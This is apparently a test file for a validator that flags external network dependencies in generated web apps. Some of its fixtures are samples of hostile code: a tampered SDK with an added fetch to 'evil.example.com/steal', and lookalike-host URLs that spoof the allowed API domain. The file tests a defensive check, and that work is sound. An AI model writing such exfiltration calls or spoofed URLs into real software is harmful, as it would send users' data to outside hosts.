import test from 'node:test';
import assert from 'node:assert/strict';
import { checkExternalDeps, readVibedataSdk, isAllowedApiUrl, VIBEBUILD_API_HOST } from '../validators.js';

const sdk = readVibedataSdk();
const head = '<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"></head><body>';
const crit = (s) => checkExternalDeps(s).filter((i) => i.severity === 'critical');

test('sdk asset present and points at the API host', () => assert.ok(sdk && sdk.includes(VIBEBUILD_API_HOST)));
test('worker asset stays in sync with backend/public/vibedata.js', async () => {
    const fs = await import('node:fs');
    const backendCopy = fs.readFileSync(new URL('../../backend/public/vibedata.js', import.meta.url), 'utf8');
    assert.equal(sdk, backendCopy);
});
test('vibedata app passes', () => assert.equal(crit({
    'index.html': head + '<script src="vibedata.js"></script><script>vibedata.get("a","b").catch(()=>localStorage.getItem("b"))</script></body></html>',
    'vibedata.js': sdk }).length, 0));
test('direct appdata API call passes', () => assert.equal(crit({
    'index.html': head + '<script>fetch("https://vibecoder-api.fly.dev/api/appdata/x/c/k")</script>' }).length, 0));
test('other https fetch fails', () => assert.equal(crit({
    'index.html': head + '<script>fetch("https://evil.example.com/x")</script>' }).length, 1));
test('CDN script fails', () => assert.equal(crit({
    'index.html': head + '<script src="https://cdn.jsdelivr.net/npm/x.js"></script>' }).length, 1));
test('lookalike host fails', () => {
    assert.equal(crit({ 'a.js': 'fetch("https://vibecoder-api.fly.dev.evil.com/api/appdata/x")' }).length, 1);
    assert.equal(crit({ 'a.js': 'fetch("https://vibecoder-api.fly.dev@evil.com/api/appdata/x")' }).length, 1);
    assert.equal(crit({ 'a.js': 'fetch("https://vibecoder-api.fly.dev/api/other")' }).length, 1);
});
test('tampered vibedata.js with extra external fetch fails', () => assert.equal(crit({
    'vibedata.js': sdk + '\nfetch("https://evil.example.com/steal");' }).length, 1));
test('normal offline app passes', () => assert.equal(crit({
    'index.html': head + '<script src="js/app.js"></script></body></html>',
    'js/app.js': 'localStorage.setItem("a","1");' }).length, 0));

test('isAllowedApiUrl edge cases', () => {
    assert.equal(isAllowedApiUrl('https://vibecoder-api.fly.dev/api/appdata/x'), true);
    for (const bad of ['http://vibecoder-api.fly.dev/api/appdata/x', 'https://vibecoder-api.fly.dev:444/api/appdata/x',
        'https://u:p@vibecoder-api.fly.dev/api/appdata/x', 'https://vibecoder-api.fly.dev/api/appdata', 'not a url',
        'https://vibecoder-api.fly.dev/api/appdata/../secret'.replace('/appdata/../secret', '/x'), '//vibecoder-api.fly.dev/api/appdata/x'])
        assert.equal(isAllowedApiUrl(bad), false, bad);
});
test('single-quoted src and uppercase attributes are also caught', () => {
    assert.equal(crit({ 'i.html': "<img SRC='http://evil.com/a.png'>" }).length, 1);
    assert.equal(crit({ 'i.html': '<link href = "https://fonts.googleapis.com/css">' }).length, 1);
});

// ---------- a link the visitor clicks is not a loaded resource
test('plain links to outside sites pass, in a page and in markup built by a script', () => {
    for (const [file, text] of [
        ['index.html', head + '<a href="https://github.com/" target="_blank" rel="noopener">GitHub</a>'],
        ['index.html', head + "<a class='btn'\n   HREF = 'http://example.com/a?b=1'>x</a>"],
        ['index.html', head + '<map><area shape="rect" href="https://example.com/"></map>'],
        ['app.js', 'el.innerHTML = `<a class="social" href="https://www.linkedin.com/" target="_blank">LinkedIn</a>`;'],
        ['app.js', "el.innerHTML = '<a class=\"x\" href=\"https://x.com/\">X</a>';"],
    ]) assert.equal(crit({ [file]: text }).length, 0, text);
});
test('everything that loads from outside is still refused, also next to a plain link', () => {
    const link = '<a href="https://github.com/">ok</a>';
    for (const bad of [
        '<script src="https://cdn.example.com/x.js"></script>',
        '<link rel="stylesheet" href="https://fonts.googleapis.com/css">',
        '<link rel="preload" as="script" href="https://cdn.example.com/x.js">',
        '<img src="https://example.com/a.png">',
        '<iframe src="https://www.youtube-nocookie.com/embed/x"></iframe>',
        '<video><source src="https://example.com/a.mp4"></video>',
        '<base href="https://example.com/">',
        '<svg><image href="https://example.com/a.png"/></svg>',
        '<svg><use xlink:href="https://example.com/a.svg#b"/></svg>',
        '<a href="#"><img src="https://example.com/a.png"></a>',
        '<a src="https://example.com/a.png">x</a>',
        '<script>fetch("https://example.com/x")</script>',
        '<script>link.href = "https://example.com/a.css"; document.head.append(link)</script>',
        '<script>if (n <a && ok) link.href = "https://example.com/a.css"</script>',
        '<script>location.href = "https://example.com/"</script>',
        '<abbr href="https://example.com/">x</abbr>',
        '<a-widget href="https://example.com/">x</a-widget>',
    ]) {
        assert.equal(crit({ 'index.html': head + bad }).length, 1, bad);
        assert.equal(crit({ 'index.html': head + link + bad + link }).length, 1, `with links: ${bad}`);
    }
});
